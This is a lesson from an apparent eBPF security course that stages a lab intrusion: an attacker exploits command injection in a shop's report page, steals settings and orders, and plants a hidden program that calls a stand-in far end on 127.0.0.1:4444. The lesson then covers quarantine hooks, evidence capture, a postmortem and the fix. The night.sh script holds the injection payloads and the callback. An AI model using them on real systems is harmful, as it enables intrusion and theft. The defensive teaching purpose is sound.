# 08 From alarm to postmortem

## The problem

It's night, the telephone rings, and it's real. Now you'll find out whether all this was worth it. Four questions come at once: what's going on, how do I stop it, what have they got, and why could it happen?

Most people do the wrong thing first. They stop the process, restart the machine, and put in the backup. In the morning, everything runs. And nobody can say any more what was taken, or whether the hole is still open.

## The mental model

- **An alarm is one frame of a film.** Your record is the film. Go back from the frame to where it began, and forward to where it ends.
- **Stop it without destroying it.** A process has things that are nowhere else: its memory, its open files, sometimes its only copy of itself. If you end it, they're gone.
- **Three kinds of sentences:** what you *know* (there's an event for it), what you *assume*, and what you *don't know*. A report that mixes them does harm.
- **People aren't causes.** "Ada made a mistake" explains nothing, because somebody will always make one. *Why was one mistake enough?*

## The pattern

Look at the record. Put the process into quarantine. Keep the evidence. End it. Close the hole, and make sure that it stays closed. Then write down what happened, with an event behind each sentence.

## Build it

### Step 1. The night

<!-- edit: actor/src/main.rs -->
~~~rust
use std::fs::File;
~~~
~~~rust
use std::fs::File;
use std::io::Write;
~~~

<!-- edit: actor/src/main.rs -->
~~~rust
        ["ways"] => ways::all(),
        _ => panic!("actor storm N | connect ADDRESS | read FILE... | slip FROM TO | ways"),
~~~
~~~rust
        ["stay", address] => {
            // Hold on to one connection, and report to whoever is at the other end.
            let mut far = TcpStream::connect(address).unwrap();
            while far.write_all(b"still here\n").is_ok() {
                std::thread::sleep(std::time::Duration::from_millis(20));
            }
            std::thread::sleep(std::time::Duration::from_secs(60)); // and if that doesn't work any more, wait for a better day
        }
        ["run", program, ref rest @ ..] => println!("actor: {:?}", std::process::Command::new(program).args(rest).status()),
        ["ways"] => ways::all(),
        _ => panic!("actor storm N | connect ADDRESS | read FILE... | slip FROM TO | stay ADDRESS | run PROGRAM... | ways"),
~~~

<!-- file: guest/night.sh -->
~~~bash
# One night. The shop is open, and somebody finds the hole. If there's a file "answer", it's what you do about it.
. ./town.sh
town 2> /dev/null
nc -l -p 4444 > out/far-end & # it's somebody else's machine, somewhere far away
cat > night <<'EOF'
. ./town.sh
open_shop
visitors() { for id in 101 107 113 119; do ask "/order?id=2026-12-28-$id"; done; }
visitors; ask '/report?day=2026-12-27'
ask '/report?day=x;id;'
visitors
ask '/report?day=x;ls+/srv;cat+/srv/settings;'
visitors
ask '/report?day=x;cp+/srv/actor+/tmp/.cache;/tmp/.cache+read+/srv/orders/*;'
ask '/report?day=x;(/tmp/.cache+stay+127.0.0.1:4444+%26)+>+/dev/null+2>%261;'
visitors
ask '/report?day=x;rm+/tmp/.cache;'
sleep 0.5
if [ -e answer.sh ]; then . ./answer.sh > out/answer; fi
visitors
EOF
sensor out/night.ndjson sh ./night > /dev/null 2>&1
if [ -e out/answer ]; then cat out/answer; fi
echo "the far end has heard $(wc -l < out/far-end) lines"
~~~

You know this shop's hole by now, so read the attacker's lines, too. They look around, read the settings, take the orders, and leave a program that keeps a connection. Then they delete its file.

<!-- run: ./build.sh && ./vm.sh guest/night.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh && rm -f watch.db && python3 store.py out/night.ndjson watch.db && python3 rules.py watch.db -->

~~~bash
./build.sh
./vm.sh guest/night.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh
rm -f watch.db && python3 store.py out/night.ndjson watch.db
python3 rules.py watch.db
~~~

~~~text
$ ./build.sh
$ ./vm.sh guest/night.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh
the far end has heard 30 lines
$ rm -f watch.db && python3 store.py out/night.ndjson watch.db
439 events of 1 boots
$ python3 rules.py watch.db
high   the shop has started something that its report doesn't need
       event 132, user 2000, exec /bin/id, and 5 more like it
       ? > /bin/sh > /bin/su > /bin/sh > /srv/shop > /bin/sh
high   a program has read a secret that isn't its own
       event 178, user 2000, open /srv/settings
       ? > /bin/sh > /bin/su > /bin/sh > /srv/shop > /bin/sh > /bin/cat
medium a program was started from a place where everybody may write
       event 224, user 2000, exec /tmp/.cache, and 1 more like it
       ? > /bin/sh > /bin/su > /bin/sh > /srv/shop > /bin/sh
medium one process has opened more than 20 orders of different days in ten seconds
       event 265, user 2000, open /srv/orders/2026-12-27-100
       ? > /bin/sh > /bin/su > /bin/sh > /srv/shop > /bin/sh > /tmp/.cache
high   the shop talks to somebody new
       event 364, user 2000, connect 127.0.0.1:4444
       ? > /bin/sh > /bin/su > /bin/sh > /srv/shop > /bin/sh > /tmp/.cache
~~~

Five calls. The first one came at the very first strange program, before anything was taken. Now you want the film:

<!-- file: story.py -->
~~~python
"""story.py DATABASE PROGRAM: what the programs did that this one has started, in the order of time."""
import sqlite3
import sys
from itertools import groupby
from pathlib import PurePath

service = sys.argv[2]
rows = sqlite3.connect(sys.argv[1]).execute(
    "SELECT time, pid, start, kind, what, writes, chain FROM events WHERE chain LIKE ? ORDER BY start, number", (f"%> {service} >%",)
)
for (pid, _), events in groupby(rows, key=lambda r: (r[1], r[2])):
    events = list(events)
    started = {what for *_, kind, what, _, _ in events if kind == "exec"}  # to start a file, you have to open it. We don't need both
    lines = [r for r in events if r[3] != "open" or r[4] not in started and not r[4].startswith("/lib")]
    # Many files of one directory, one after the other, are one line.
    for _, same in groupby(lines, key=lambda r: (r[3], r[5], PurePath(r[4]).parent if r[3] == "open" else r[4], r[6])):
        same = list(same)
        time, *_, kind, what, writes, chain = same[0]
        verb = {"exec": "starts", "open": "writes" if writes else "reads", "connect": "talks to"}[kind]
        if len(same) > 1:
            what = f"{len(same)} files in {PurePath(what).parent}"
        print(f"{time / 1e9:.3f} s {pid:>4}  {chain.split(service, 1)[1].removeprefix(' > ')} {verb} {what}")
~~~

<!-- run: python3 story.py watch.db /srv/shop -->

~~~bash
python3 story.py watch.db /srv/shop
~~~

~~~text
$ python3 story.py watch.db /srv/shop
0.773 s  124  /bin/sh reads /srv/orders
0.773 s  124  /bin/sh starts /bin/cat
0.774 s  124  /bin/sh > /bin/cat reads 40 files in /srv/orders
0.773 s  125  /bin/sh starts /bin/wc
0.777 s  129  /bin/sh starts /bin/cat
0.778 s  130  /bin/sh starts /bin/id
0.779 s  130  /bin/sh > /bin/id reads /etc/passwd
0.779 s  131  /bin/sh reads /lab
0.780 s  132  /bin/sh starts /bin/wc
0.788 s  144  /bin/sh starts /bin/cat
0.788 s  145  /bin/sh starts /bin/ls
0.789 s  145  /bin/sh > /bin/ls reads /srv
0.789 s  146  /bin/sh starts /bin/cat
0.790 s  146  /bin/sh > /bin/cat reads /srv/settings
0.790 s  147  /bin/sh reads /lab
0.790 s  148  /bin/sh starts /bin/wc
0.799 s  159  /bin/sh reads /srv/orders
0.797 s  160  /bin/sh starts /bin/cat
0.798 s  161  /bin/sh starts /bin/cp
0.798 s  161  /bin/sh > /bin/cp reads /srv/actor
0.799 s  161  /bin/sh > /bin/cp writes /tmp/.cache
0.799 s  162  /bin/sh starts /tmp/.cache
0.799 s  162  /bin/sh > /tmp/.cache reads 120 files in /srv/orders
0.801 s  163  /bin/sh reads /lab
0.801 s  164  /bin/sh starts /bin/wc
0.804 s  168  /bin/sh starts /bin/cat
0.805 s  169  /bin/sh writes /dev/null
0.806 s  170  /bin/sh reads /dev/null
0.806 s  170  /bin/sh starts /tmp/.cache
0.806 s  170  /bin/sh > /tmp/.cache talks to 127.0.0.1:4444
0.806 s  171  /bin/sh reads /lab
0.807 s  172  /bin/sh starts /bin/wc
0.814 s  184  /bin/sh starts /bin/cat
0.815 s  185  /bin/sh starts /bin/rm
0.816 s  186  /bin/sh reads /lab
0.816 s  187  /bin/sh starts /bin/wc
~~~

Read it slowly, line by line. The first few are the honest report: `cat`, 40 files, `wc`. Then there's an `id` where none should be. Say aloud what each of the following lines means. Can you name the moment in which it became expensive?

### Step 2. Quarantine

You've had these hooks since lesson 03, and each time they said "I don't mind". Now they may say no:

<!-- edit: kernel/src/main.rs -->
~~~rust
use aya_ebpf::maps::{LruHashMap, PerCpuArray, RingBuf};
~~~
~~~rust
use aya_ebpf::maps::{HashMap, LruHashMap, PerCpuArray, RingBuf};
~~~

<!-- edit: kernel/src/main.rs -->
~~~rust
#[map]
static LOST: PerCpuArray<u64> = PerCpuArray::with_max_entries(1, 0);
~~~
~~~rust
/// Processes that may do nothing new any more, and when each of them began.
#[map]
static LOCKED: HashMap<u32, u64> = HashMap::with_max_entries(1024, 0);
#[map]
static LOST: PerCpuArray<u64> = PerCpuArray::with_max_entries(1, 0);

const NO: i32 = -1; // EPERM, "operation not permitted"

/// locked: is this process in quarantine? If we've forgotten when it began, we say yes.
#[inline(always)]
fn locked() -> bool {
    let pid = (bpf_get_current_pid_tgid() >> 32) as u32;
    let Some(start) = (unsafe { LOCKED.get(&pid) }) else { return false };
    unsafe { PROCESSES.get(&pid) }.is_none_or(|p| p.start == *start)
}

/// No new processes and no new threads for somebody in quarantine. So nobody can slip out of it.
#[lsm(hook = "task_alloc")]
pub fn born(_: LsmContext) -> i32 {
    if locked() { NO } else { 0 }
}
~~~

<!-- edit: kernel/src/main.rs -->
~~~rust
        return 0;
    };
~~~
~~~rust
        return if locked() { NO } else { 0 };
    };
~~~

<!-- edit: kernel/src/main.rs -->
~~~rust
    place.submit(0);
    0
}
~~~
~~~rust
    place.submit(0);
    if locked() && (kind != OPEN || mode & 2 != 0) { NO } else { 0 } // reading stays allowed. It does no harm if nothing can leave
}
~~~

<!-- edit: kernel/src/main.rs -->
~~~rust
    if to.is_null() {
        return 0;
    }
~~~
~~~rust
    if to.is_null() {
        return if locked() { NO } else { 0 }; // this also ends connections that were there before
    }
~~~

<!-- edit: sensor/src/main.rs -->
~~~rust
use aya::maps::{PerCpuArray, RingBuf};
~~~
~~~rust
use aya::maps::{HashMap, PerCpuArray, RingBuf};
~~~

<!-- edit: sensor/src/main.rs -->
~~~rust
const HOOKS: [(&str, &str); 4] =
    [("exec", "bprm_check_security"), ("open", "file_open"), ("connect", "socket_connect"), ("send", "socket_sendmsg")];
~~~
~~~rust
const HOOKS: [(&str, &str); 5] = [
    ("exec", "bprm_check_security"),
    ("open", "file_open"),
    ("connect", "socket_connect"),
    ("send", "socket_sendmsg"),
    ("born", "task_alloc"),
];
const LOCK: &str = "/run/sensor.lock"; // write "PID START" into it, and this process may do nothing new any more
~~~

<!-- edit: sensor/src/main.rs -->
~~~rust
    let mut events = RingBuf::try_from(kernel.take_map("EVENTS").ok_or("no map EVENTS")?)?;

    let lost = || lost.get(&0, 0).map(|each| each.iter().sum::<u64>());
~~~
~~~rust
    let mut events = RingBuf::try_from(kernel.take_map("EVENTS").ok_or("no map EVENTS")?)?;

    let mut locked: HashMap<_, u32, u64> = HashMap::try_from(kernel.take_map("LOCKED").ok_or("no map LOCKED")?)?;

    let lost = || lost.get(&0, 0).map(|each| each.iter().sum::<u64>());
~~~

<!-- edit: sensor/src/main.rs -->
~~~rust
        }
        if beat.elapsed() > Duration::from_secs(1) {
~~~
~~~rust
        }
        let wish = std::fs::read_to_string(LOCK).unwrap_or_default();
        if wish.ends_with('\n') { // before that, somebody is still writing it
            if let [pid, start] = wish.split_whitespace().filter_map(|n| n.parse().ok()).collect::<Vec<u64>>()[..] {
                locked.insert(&(pid as u32), &start, 0)?;
                log.note(json!({"kind": "lock", "what": format!("{pid} {start}")}))?;
            }
            std::fs::remove_file(LOCK)?;
        }
        if beat.elapsed() > Duration::from_secs(1) {
~~~

- A process in quarantine starts nothing, writes to no new file, and talks to nobody. It isn't dead. It's in a room without a door.
- It can't have children, either. Or else it could make one that isn't on the list.
- `is_none_or`: if we don't know any more when the process began, it stays locked. **If in doubt, the lock holds.** For the noise in lesson 07, it was "if in doubt, report". Each time, ask which mistake is cheaper.

- Each lock goes into the record, like everything else. While this lesson was being written, there was a VM without the directory `/run`. The command failed, the script went on, and the far end kept on hearing from the process. Everybody thought that it was locked. **Never believe that a lock holds. Look.** So the script below waits until the record says so.

And what you do in that night. You'd type this by hand. Here, the VM does it for you:

<!-- file: guest/answer.sh -->
~~~bash
# What you do about it. The alarm says: some process talks to 127.0.0.1:4444. Which one, and since when?
event=$(grep '"what":"127.0.0.1:4444"' out/night.ndjson | head -1)
number() { echo "$event" | grep -o "\"$1\":[0-9]*" | cut -d : -f 2; }
pid=$(number pid)

echo "$pid $(number start)" > /run/sensor.lock # first, make sure that nothing changes any more
until grep -q '"kind":"lock"' out/night.ndjson; do sleep 0.01; done # believe the record, and not your command
heard=$(wc -l < out/far-end)

evidence=out/evidence && mkdir -p $evidence # then, keep what would be gone with the process
cp /proc/$pid/exe $evidence/program # its file was deleted. While it runs, the kernel still has it
tr '\0' '\n' < /proc/$pid/cmdline > $evidence/command
cp /proc/$pid/maps /proc/$pid/status $evidence/
ls -l /proc/$pid/fd > $evidence/files
sha256sum $evidence/* | tee $evidence/sums

sleep 0.3
echo "since the lock, the far end has heard $(($(wc -l < out/far-end) - heard)) more lines"
grep State /proc/$pid/status
kill -9 $pid # and only now, end it
~~~

<!-- run: ./build.sh && ./vm.sh guest/night.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh guest/answer.sh && mkdir -p incident && cp -r out/night.ndjson out/evidence incident/ && cat incident/evidence/command && sha256sum incident/evidence/program bin/actor -->

~~~bash
./build.sh
./vm.sh guest/night.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh guest/answer.sh
mkdir -p incident && cp -r out/night.ndjson out/evidence incident/
cat incident/evidence/command
sha256sum incident/evidence/program bin/actor
~~~

~~~text
$ ./build.sh
$ ./vm.sh guest/night.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh guest/answer.sh
772ff7d351f8ee0a09c3bf631db95cf814e58a64be1f753907ae3ddd608b071f  out/evidence/command
6363215253ee51117f756078e39325574279e08fdf3100f87ded4faba2b4155b  out/evidence/files
2056b31d2d40ad4c4147350ffbb8ac9ffc37ec5541b51637fd4088901cc28f6f  out/evidence/maps
20df08782ecbf95dd7821fdc8c5e8370d3c058845d3586f1a678ae9c62b3e98a  out/evidence/program
71eb8c884fee3eb944a2c79abe12fe0d98ec959f242c3c1e604c9413627c3d03  out/evidence/status
since the lock, the far end has heard 0 more lines
State:	S (sleeping)
the far end has heard 26 lines
$ mkdir -p incident && cp -r out/night.ndjson out/evidence incident/
$ cat incident/evidence/command
/tmp/.cache
stay
127.0.0.1:4444
$ sha256sum incident/evidence/program bin/actor
20df08782ecbf95dd7821fdc8c5e8370d3c058845d3586f1a678ae9c62b3e98a  incident/evidence/program
20df08782ecbf95dd7821fdc8c5e8370d3c058845d3586f1a678ae9c62b3e98a  bin/actor
~~~

The connection was open, and from one moment to the next, nothing goes through it any more. The process doesn't notice that it's being looked at. And you have its program, although the attacker had deleted it. (The hash says that it's our `actor`. In real life, you'd now ask others whether they know this hash.) If you'd stopped the process first, this file would be gone for good.

### Step 3. What happened

Now write. Not next week: people forget quickly, and then they remember what they'd like to be true.

<!-- file: postmortem.md -->
~~~markdown
# Somebody was in the shop

One night of December 2026. Written by Ada, read by Bob. This page looks for causes, and not for somebody to blame.

## What it means for our customers

Somebody could read all 120 orders of three days, and the password of the shop's database. We have to assume that they have them. We'll tell the customers.

## What happened

- A stranger had a program of their choice started by the shop, through the page for the daily report. [exec /bin/id by /bin/sh]
- They read the shop's settings, with the password of the database in them. [open /srv/settings by /bin/cat]
- They put a program of their own into a place where everybody may write. [open /tmp/.cache by /bin/cp]
- With it, they read the orders of all days. [open /srv/orders/* by /tmp/.cache]
- It connected to an address that we don't know. [connect 127.0.0.1:4444 by /tmp/.cache]
- They deleted its file. [exec /bin/rm by /bin/sh]
- We put the process into quarantine. [lock * by *]

## How we noticed

The rule `service-shell` called at the first strange program. The four calls after it showed how far it went.

## What we don't know

- What went over the connection. We see that somebody is talking, and not what they say.
- Whether anybody has used the hole before we had a sensor.
- Whether the password of the database was used from elsewhere. The database has no record of its own.

## Why it could happen

- The report put a text from a stranger into a line for the shell.
- We knew that the report needs a shell, and wrote an exception for it. Nobody asked why it needs one.
- The shop may read all orders at any time, and may connect to any address.

## What we change

| What | Who | Until | How we know that it's done |
|---|---|---|---|
| The report works without a shell, and the exception in the rule is gone | Ada | done | `test_rules.py`, with a stand-in for the shop |
| The database gets a new password | Bob | today | The old one is refused |
| The shop may connect to its database and to nobody else | Bob | Friday | A test that tries it and gets a no |
| The database writes down who logs in | Ada | next week | Its record is in the store |
~~~

Behind each sentence about what happened, there's a piece of evidence. So a program can check it:

<!-- file: cites.py -->
~~~python
"""cites.py REPORT DATABASE: is there an event for each thing that the report says has happened?

A line under "## What happened" ends with its evidence: [KIND WHAT by PROGRAM]. * stands for anything.
"""
import re
import sqlite3
import sys

report, db = open(sys.argv[1]).read(), sqlite3.connect(sys.argv[2])
happened = report.split("## What happened", 1)[1].split("\n## ", 1)[0]
wrong, first, before = 0, None, 0
for line in happened.splitlines():
    if not line.startswith("- "):
        continue
    cite = re.search(r"\[(\w+) (\S+) by (\S+)\]$", line)
    found = cite and db.execute(
        "SELECT min(time), min(number), count(*) FROM events WHERE kind = ? AND what GLOB ? AND ifnull(program, '') GLOB ?", cite.groups()
    ).fetchone()
    if not cite or not found[2]:
        wrong += 1
        print(f"NO EVIDENCE  {line[2:]}")
        continue
    time, number, count = found
    first = first or time
    if time < before:
        wrong += 1
        print(f"WRONG ORDER  {line[2:]}")
    before = max(before, time)
    print(f"{(time - first) / 1e6:+8.0f} ms  {count:>4} x, first is event {number:<4} {cite[0]}")
sys.exit(wrong > 0)
~~~

<!-- run: python3 store.py incident/night.ndjson incident/night.db && python3 cites.py postmortem.md incident/night.db -->

~~~bash
python3 store.py incident/night.ndjson incident/night.db
python3 cites.py postmortem.md incident/night.db
~~~

~~~text
$ python3 store.py incident/night.ndjson incident/night.db
504 events of 1 boots
$ python3 cites.py postmortem.md incident/night.db
      +0 ms     1 x, first is event 132  [exec /bin/id by /bin/sh]
     +10 ms     1 x, first is event 178  [open /srv/settings by /bin/cat]
     +18 ms     1 x, first is event 221  [open /tmp/.cache by /bin/cp]
     +19 ms   120 x, first is event 225  [open /srv/orders/* by /tmp/.cache]
     +25 ms     1 x, first is event 364  [connect 127.0.0.1:4444 by /tmp/.cache]
     +33 ms     1 x, first is event 405  [exec /bin/rm by /bin/sh]
    +541 ms     1 x, first is event 429  [lock * by *]
~~~

Look at the times. From the first program to the open connection, it took less than a tenth of a second. (A person would need minutes. But attackers have scripts, too.) **You'll nearly always come after the damage.** That's why "how do we stop them faster" is only half of the answer, and "why could they get this far" is the other one.

### Step 4. Close it

The exception in your rule was there because the report used a shell. So go to the cause:

<!-- edit: shop/src/main.rs -->
~~~rust
use std::net::{TcpListener, TcpStream};
use std::process::Command;

/// decode turns %20 and + back into what they stand for.
~~~
~~~rust
use std::net::{TcpListener, TcpStream};

/// decode turns %20 and + back into what they stand for.
~~~

<!-- edit: shop/src/main.rs -->
~~~rust
    let out = Command::new("/bin/sh").args(["-c", &format!("cat /srv/orders/{day}-* | wc -l")]).output()?;
    Ok(String::from_utf8_lossy(&out.stdout).into_owned())
~~~
~~~rust
    let day = format!("{day}-");
    let orders = std::fs::read_dir("/srv/orders")?.flatten().filter(|file| file.file_name().to_string_lossy().starts_with(&day));
    Ok(format!("{}\n", orders.count()))
~~~

And now, the rule may be as strict as you wanted it to be from the start:

<!-- edit: rules/service-shell.sql -->
~~~sql
-- high: the shop has started something that its report doesn't need
-- Why: the report needs a shell, cat and wc. (The shop's people know that this is ugly.) Anything else is somebody's idea.
-- Do: look at what comes after this program in the chain.
SELECT boot, number FROM events
WHERE kind = 'exec'
  AND (program = '/srv/shop' AND what <> '/bin/sh'
    OR chain LIKE '%> /srv/shop > /bin/sh' AND what NOT IN ('/bin/cat', '/bin/wc'))
~~~
~~~sql
-- high: the shop has started another program
-- Why: it answers questions. It needs nobody's help for that, but an attacker needs it for nearly everything.
-- Do: look at what comes after this program in the chain.
SELECT boot, number FROM events
WHERE kind = 'exec'
  AND program = '/srv/shop'
~~~

The scenes used the hole. It's gone, and they still have to test the rules. So somebody plays the bad shop:

<!-- edit: guest/town.sh -->
~~~bash
    su shop -c /srv/shop &
    until ask / > /dev/null 2>&1; do sleep 0.02; done
}
~~~
~~~bash
    cp shop /srv/new && mv /srv/new /srv/shop
    su shop -c /srv/shop &
    until ask / > /dev/null 2>&1; do sleep 0.02; done
}
stand_in() { cp actor /srv/new && mv /srv/new /srv/shop; } # it plays a shop that does what the real one never should
~~~

<!-- edit: cases/shell-in-the-shop.scene -->
~~~bash
open_shop
ask '/report?day=x;id;'
~~~
~~~bash
stand_in
su shop -c '/srv/shop run /bin/id'
~~~

<!-- edit: cases/call-home.scene -->
~~~bash
# expect: service-shell /srv/actor
# expect: strange-connection 127.0.0.1:4444
open_shop
ask '/report?day=x;/srv/actor+connect+127.0.0.1:4444;'
~~~
~~~bash
# expect: strange-connection 127.0.0.1:4444
stand_in
su shop -c '/srv/shop connect 127.0.0.1:4444'
~~~

<!-- edit: cases/quiet-day.scene -->
~~~bash
/srv/new-version/setup
~~~
~~~bash
/srv/new-version/setup
ask '/report?day=x;id;'
~~~

<!-- run: ./build.sh && ./record.sh && python3 test_rules.py && ./vm.sh guest/night.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh && rm -f watch.db && python3 store.py out/night.ndjson watch.db && python3 rules.py watch.db -->

~~~bash
./build.sh
./record.sh
python3 test_rules.py
./vm.sh guest/night.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh
rm -f watch.db && python3 store.py out/night.ndjson watch.db
python3 rules.py watch.db
~~~

~~~text
$ ./build.sh
$ ./record.sh
$ python3 test_rules.py
9 rules, 10 cases: ok
$ ./vm.sh guest/night.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh
the far end has heard 0 lines
$ rm -f watch.db && python3 store.py out/night.ndjson watch.db
209 events of 1 boots
$ python3 rules.py watch.db
~~~

The same night, the same visitor, and the telephone doesn't ring, because nothing happens. The attack is now a line in `quiet-day`.

## Break it

The report goes to the boss, and it comes back with one sentence added. It sounds good, and everybody would like it to be true:

<!-- run: sed '/^- They deleted/i - No orders have left our machine.' postmortem.md > /tmp/nicer.md && { python3 cites.py /tmp/nicer.md incident/night.db || echo "exit $?"; } -->

~~~bash
sed '/^- They deleted/i - No orders have left our machine.' postmortem.md > /tmp/nicer.md
python3 cites.py /tmp/nicer.md incident/night.db || echo "exit $?"
~~~

~~~text
$ sed '/^- They deleted/i - No orders have left our machine.' postmortem.md > /tmp/nicer.md
$ python3 cites.py /tmp/nicer.md incident/night.db || echo "exit $?"
      +0 ms     1 x, first is event 132  [exec /bin/id by /bin/sh]
     +10 ms     1 x, first is event 178  [open /srv/settings by /bin/cat]
     +18 ms     1 x, first is event 221  [open /tmp/.cache by /bin/cp]
     +19 ms   120 x, first is event 225  [open /srv/orders/* by /tmp/.cache]
     +25 ms     1 x, first is event 364  [connect 127.0.0.1:4444 by /tmp/.cache]
NO EVIDENCE  No orders have left our machine.
     +33 ms     1 x, first is event 405  [exec /bin/rm by /bin/sh]
    +541 ms     1 x, first is event 429  [lock * by *]
exit 1
~~~

There's no event that says so, and there can't be one. You have no evidence that the orders left. **That isn't evidence that they stayed.** A program read all of them, and a moment later, a program with the same file spoke to a stranger. What you may write is: "We don't know, so we assume the worst."

This sentence costs a lot. You have to tell your customers, and in many countries the law says how fast. It's still cheaper than the other sentence, if somebody finds the orders next month.

What would you need, so that you can say more next time? The number of bytes that went out is in the kernel, too. That's an idea for a new hook, and for the last table in your report.

## Check it

1. Your quarantine lets the process go on reading. Why isn't that a problem, and when would it be one?
2. In the table "What we change", there's a column for how you know that it's done. What happens without it?
3. The attacker has become root. Which parts of your answer to this night still hold?

<details><summary>Answers</summary>

1. It can't pass on what it reads: no connection, no new file, no child. It'd be a problem if there's a way out that you don't watch, like a file that's already open for writing, or memory that it shares with another process. Write these ways down. They belong in the table from lesson 03.
2. Then "done" means that somebody said so. Half a year later, the same thing happens again, and there's a report in which it was solved. The best entry in this column is a test that fails today.
3. The record up to that moment, as far as its heads have reached another machine. Root can unload your programs, take the lock away, and write to the evidence. So from then on, the machine itself is no witness any more. You take it off the network from *outside*, and look at its disk from another machine.

</details>

**Explain it:** Why do you lock before you look, and look before you end it? What's the difference between "there's no evidence that they took it" and "they didn't take it"? Why is "somebody made a mistake" never the end of a report?

**Read.** A real report, and a good one: [*GitLab's postmortem of the database outage of January 31*](https://about.gitlab.com/blog/postmortem-of-database-outage-of-january-31/) (2017). It isn't about an attack. Look at how it asks "why" again and again, and mark each sentence as known, assumed or unknown.
